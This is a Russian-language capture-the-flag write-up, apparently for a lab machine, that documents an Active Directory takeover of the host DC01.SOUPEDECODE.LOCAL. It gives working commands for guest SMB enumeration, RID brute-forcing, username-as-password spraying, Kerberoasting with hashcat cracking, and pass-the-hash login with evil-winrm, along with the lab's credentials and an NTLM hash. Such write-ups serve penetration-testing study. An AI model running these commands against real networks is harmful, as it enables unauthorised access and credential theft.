<img width="1767" height="268" alt="1" src="https://github.com/user-attachments/assets/f07104f3-7d6b-4127-aa7f-012a3a67b379" />

1. Сбор информации, отслеживать меня некому, поэтому сразу стараюсь собрать информацию по максимому, в том числе и по нестандартным портам

<img width="1396" height="670" alt="1" src="https://github.com/user-attachments/assets/dc9f0ca2-4f4d-49f7-8cf3-d23f5a2274b6" />

2. По результатам сканирования становится понятно, что есть контроллер доменов, так же я вижу имя хоста и домена SOUPEDECODE.LOCAL и DC01.SOUPEDECODE.LOCAL
3. Сразу вношу изменения в файл /etc/hosts

<img width="646" height="226" alt="1" src="https://github.com/user-attachments/assets/754c4fce-0a6d-4957-987a-1caa8a99a61a" />

4. Используя утилиту nxc ищу общие ресурсы SMB и обнаруживаю, что вход в систему разрешен в качестве гостя и предоставлено право на чтение общего ресурса IPC$.

<img width="1703" height="300" alt="1" src="https://github.com/user-attachments/assets/e7b44e94-fb84-4e34-b646-6335818baa38" />

флаг -u обозначает имя пользователя в данном случае это guest, флаг -p обозначает пароль, в данном случае он пустой, флаг --shares ищет доступные шары

5. Используя доступ к общему ресурсу IPC$, я можегу выполнить атаку методом подбора  RID с помощью nxc для перечисления пользователей домена.
Для этого использую команду nxc smb dc01.soupedecode.local -u 'guest' -p '' --rid-brute 3000 | grep SidTypeUser | cut -d '\' -f 2 | cut -d ' ' -f 1 > usernames.txt, где флаг --rid-brute 3000 перебирает 3000 наиболее распространенных RID и после этого отсортированные результаты сохраняются в файл usernames.txt исключая служебные имена.

<img width="1552" height="391" alt="1" src="https://github.com/user-attachments/assets/45f8a7b6-a0d4-44a5-bb81-64fb9db3a8df" />


6. После этого я попытался с использованием словарей сбрутить пароли пользователей, но у меня ничего не получилось, тогда я решил проверить а не может ли быть что имя пользователя совпадает с паролем, в жизни такое часто случается, поэтому в качестве параметров входа по имени и пароля я передал один и тот же файл

nxc smb dc01.soupedecode.local -u usernames.txt -p usernames.txt --no-bruteforce --continue-on-success

Флаг --no-bruteforce говорит о том, что не надо перебирать все пароли с файла к одному пользователю, а только брать 1 строку с файла в качестве имени и ту же строку в качестве пароля, что позволяет проверить совпадение имени пользователя с паролем
Флаг --continue-on-success предписывает продолжать перебор в случае успешного входа 

<img width="1240" height="487" alt="1" src="https://github.com/user-attachments/assets/acc39ae3-5d3b-45de-9265-dacd2f0f08bf" />

7. Было найдено одно совпадение ybob317:ybob317, поэтому сразу посмотрел шары этого пользователя

<img width="1711" height="294" alt="1" src="https://github.com/user-attachments/assets/31dbddd4-7664-474f-be77-13a9d39dab06" />

8. Захожу от этого пользователя, чтобы прочитать папку Users и возможно найти флаг пользователя

sudo smbclient //dc01.soupedecode.local/Users -U ybob317%ybob317

далее перехожу в папку ebob317, далее папка Desctop и в ней нахожу файл user.txt, с помощью команды get user.txt скачиваю этот файл себе на машину и читаю, там находится пользовательский флаг

<img width="959" height="305" alt="1" src="https://github.com/user-attachments/assets/4f827cc8-289c-4141-aa78-7fd2b27db587" />

<img width="1213" height="76" alt="1" src="https://github.com/user-attachments/assets/a494ef4e-fe2f-44cb-9ac6-0235342c494e" />

9. При наличии действительных учетных данных домена я проверяю наличие учетных записей Kerberoastable с помощью 

sudo impacket-GetUserSPNs -request -outputfile kerberoastables.txt 'SOUPEDECODE.LOCAL/ybob317:ybob317'

<img width="1115" height="335" alt="1" src="https://github.com/user-attachments/assets/4fab888d-fb03-4f2f-9ca0-d1e7043e1814" />

10. Читаю созданный фвйл kerberoastables.txt и вижу формат krb5tgs что соответствует цифровому значению 13100 в hashcat, в соответствии с этим делаю команду 

hashcat kerberoastables.txt /usr/share/wordlists/rockyou.txt -m 13100

и получаю расшифрованный пароль Password123!!

<img width="1260" height="170" alt="1" src="https://github.com/user-attachments/assets/53969e74-0c6c-47d3-843d-df91b19fea94" />

11. Теперь я могу посмотреть шары пользователя file_svc зная его пароль

<img width="1406" height="247" alt="1" src="https://github.com/user-attachments/assets/af946a4b-295d-4c4a-be29-f598e98af9ce" />

12. Вижу доступную для чтения папку backup, захожу и пытаюсь посмотреть ее содержимое 

smbclient //dc01.soupedecode.local/backup -U 'SOUPEDECODE\file_svc%Password123!!'


<img width="1054" height="223" alt="1" src="https://github.com/user-attachments/assets/c579dfbd-71dd-41b1-91a4-11e780b36624" />

13. Нахожу файл backup_extract.txt, скачиваю его себе на машину и читаю содержимое

<img width="819" height="206" alt="1" src="https://github.com/user-attachments/assets/3305642a-bc9c-45b6-9b0a-d9edb3d7bd71" />

14. Становится понятно что файл содержит имена пользователей с хэшами паролей
15. С этого файла надо получить имена пользователей и хэши, имена содержатся в первой колонке, а хэши в 4, поэтому создаю 2 файла, один с именами пользователей, второй с хэшами, для это использую команды 

cat backup_extract.txt | cut -d ':' -f 1 > backup_extract_users.txt
cat backup_extract.txt | cut -d ':' -f 4 > backup_extract_hashes.txt

<img width="646" height="104" alt="1" src="https://github.com/user-attachments/assets/7a33eb3d-d944-45b5-9e9e-a75f17e56ecf" />


16. Теперь использую пары логин и хэш обнаруживаю, что одна учетная запись FileServer действительна

<img width="1362" height="222" alt="1" src="https://github.com/user-attachments/assets/dd381bea-b701-4a1c-b269-d2508afd9858" />

17. Так же у этой учетной записи есть флаг  (Pwn3d!), что позволяет сделать вывод, что данная учетная запись имеет привелегии  рута 
18. С помощью команды evil-winrm -u 'FileServer$' -H 'e41da7e79a4c76dbd9cf79d1cb325559' -i SOUPEDECODE.LOCAL подключаюсь от пользователя FileServer$, проверяю какими правами я обладаю с помощью команды whoami /priv вижу что я рут. Перехожу в папку /Administrator/Desktop и нахожу там файл root.txt, с помощью команды type root.txt читаю флвг. Данный послежний пункт пришлось делать с AtackBox, так как через опенвпн категорически не хотела машина подключаться

<img width="1291" height="479" alt="1" src="https://github.com/user-attachments/assets/f8d51d50-b794-4c89-9974-be24b6cb346a" />

<img width="770" height="223" alt="1" src="https://github.com/user-attachments/assets/39ea3bce-5b7a-48a8-a44e-2a11aa908412" />


<img width="1341" height="614" alt="1" src="https://github.com/user-attachments/assets/26f456a2-44c8-460c-8dee-e32d8b8f64e6" />
 





 



